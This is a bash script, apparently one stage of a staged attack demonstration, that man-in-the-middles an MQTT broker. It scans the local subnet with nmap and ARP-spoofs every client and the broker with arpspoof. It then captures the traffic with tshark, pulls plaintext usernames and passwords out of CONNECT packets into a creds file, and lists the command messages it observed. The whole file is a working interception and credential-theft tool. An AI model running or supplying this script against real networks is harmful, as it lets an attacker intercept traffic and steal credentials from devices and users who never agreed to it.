#!/usr/bin/env bash
# FAZA 3 — sniff the plaintext MQTT. ARP-spoof our way between the broker and every client,
# capture the traffic, and pull the credentials and commands straight out of the packets.
source "$(dirname "$0")/lib.sh"
B="$(broker_ip)"
ME="$(my_ip)"
GW="$(ip -4 route | awk '/default/{print $3}' | head -n1)"
SECONDS_CAP="${SECONDS_CAP:-16}"
PCAP="$OUT/capture.pcap"

# Every other live host on the /24 is a client of the broker (skip the broker, us, the gateway).
mapfile -t CLIENTS < <(nmap -sn -n --max-retries 1 "$(subnet)" 2>/dev/null \
    | awk '/Nmap scan report/{print $NF}' | tr -d '()' \
    | grep -vE "^($B|$ME|$GW)$")

rule "FAZA 3 — become the man in the middle (ARP spoof: broker $B <-> ${CLIENTS[*]})"
sysctl -w net.ipv4.ip_forward=1 >/dev/null 2>&1 || true
for C in "${CLIENTS[@]}"; do
  arpspoof -i "$IFACE" -t "$C" "$B" >/dev/null 2>&1 &
  arpspoof -i "$IFACE" -t "$B" "$C" >/dev/null 2>&1 &
done
sleep 2
echo "  every client now reaches the broker through us; forwarding is on."

rule "FAZA 3 — capture MQTT for ${SECONDS_CAP}s (tshark on tcp port $PORT)"
tshark -i "$IFACE" -f "tcp port $PORT" -a duration:"$SECONDS_CAP" -w "$PCAP" >/dev/null 2>&1 || true
pkill -9 arpspoof >/dev/null 2>&1 || true
sleep 1   # let the ARP tables heal
echo "  captured $(tshark -r "$PCAP" -Y mqtt 2>/dev/null | wc -l) MQTT packets."

rule "FAZA 3 — credentials read from the CONNECT packets (clear text)"
: > "$OUT/creds.env"
tshark -r "$PCAP" -Y 'mqtt.msgtype==1 && mqtt.passwd' \
    -T fields -e ip.src -e mqtt.username -e mqtt.passwd 2>/dev/null | sort -u \
| while IFS=$'\t' read -r src user pass; do
    [ -z "$user" ] && continue
    case "$pass" in *:*) pass=$(printf '%s' "$pass" | tr -d ': ' | xxd -r -p 2>/dev/null);; esac
    printf '  %-13s user=\033[1;33m%s\033[0m  pass=\033[1;33m%s\033[0m\n' "$src" "$user" "$pass"
    { echo "SNIFFED_USER='$user'"; echo "SNIFFED_PASS='$pass'"; } >> "$OUT/creds.env"
  done
[ -s "$OUT/creds.env" ] || echo "  (no credentials captured — try a longer SECONDS_CAP)"

rule "FAZA 3 — commands seen crossing the broker (PUBLISH to commands/*)"
tshark -r "$PCAP" -Y 'mqtt.msgtype==3 and mqtt.topic contains "commands"' \
    -T fields -e mqtt.topic -e mqtt.msg 2>/dev/null | sort -u | sed 's/^/  /' \
    | head -12 || echo "  (none this window)"

echo; echo "  saved: $PCAP  and  $OUT/creds.env"
